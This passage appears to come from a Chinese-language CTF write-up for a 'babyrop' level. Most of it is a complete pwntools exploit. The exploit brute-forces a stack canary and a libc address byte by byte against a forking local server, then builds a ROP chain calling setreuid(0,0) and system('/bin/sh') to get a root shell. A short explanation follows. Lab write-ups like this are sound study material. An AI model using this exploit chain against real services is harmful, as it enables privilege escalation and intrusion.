libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")

padding = b'a' * 0x18

# stage_one: leak canary
x = 0x00
tmp = b''
canary = b''
while True:
    p = remote('127.0.0.1', 1337)
    tmp = canary
    if x > 255:
        x = 0
    y = p8(x)
    x += 1
    tmp += y
    payload = padding + tmp
    print(payload)
    p.send(payload)
    out = p.recvall()
    # print(out)
    p.close()
    if b'smashing detected ***: terminated' not in out:
        canary += y
        if len(canary) == 8:
            break
        x = 0
print("canary:", hex(u64(canary)))
pause()

# stage_two: leak libc_addr
x = 0x00
tmp = b''
libc_addr = p8(0x60)
while True:
    p = remote('127.0.0.1', 1337)
    tmp = libc_addr
    if x > 255:
        x = 0
    y = p8(x)
    x += 1
    tmp += y
    payload = padding + canary + p64(0xdeadbeef) + tmp
    print(payload)
    p.send(payload)
    out = p.recvall(1)
    p.close()
    if b'### Welcome to' in out:
        libc_addr += y
        if len(libc_addr) == 8:
            break
        x = 0
    kill_babyrop_processes()
print("libc_addr:", hex(u64(libc_addr)))
pause()

# stage_three: calculate libc_base
kill_babyrop_processes()
libc.address = u64(libc_addr) - 0x24060  # 注意是减0x60了，而不是0x83，因为我们的返回地址最低字节被手动设置了。
print("libc_addr", hex(libc.address))

# stage_four: ROP
sys_addr = libc.symbols['system']
binsh_addr = next(libc.search(b'/bin/sh'))
setreuid_addr = libc.symbols['setreuid']
print("setreuid_addr", hex(setreuid_addr))
print("binsh_addr", hex(binsh_addr))
rop = ROP(libc)
ruid = 0
euid = 0
# rop.raw(rop.ret)
rop.raw(rop.rdi)
rop.raw(ruid)
rop.raw(rop.rsi)
rop.raw(euid)
rop.raw(setreuid_addr)
rop.raw(rop.rdi)
rop.raw(binsh_addr)
rop.raw(sys_addr)
print(rop.dump())

payload = padding + canary + p64(0x0) + rop.chain()
p = remote('127.0.0.1', 1337)
p.send(payload)
p.interactive()
```

这里需要杀死后面出现的进程，为什么呢？因为每次返回地址爆破成功时，会导致重新执行main，也就会重新执行listen等等。每爆破一个字节成功，就会重新成为server，并执行到read。那么此时就是阻塞的状态，等待用户输入。所以我们需要将新出现的进程杀死。以便爆破后面的字节。

#### level15.1

改偏移即可。ROP完结撒花！
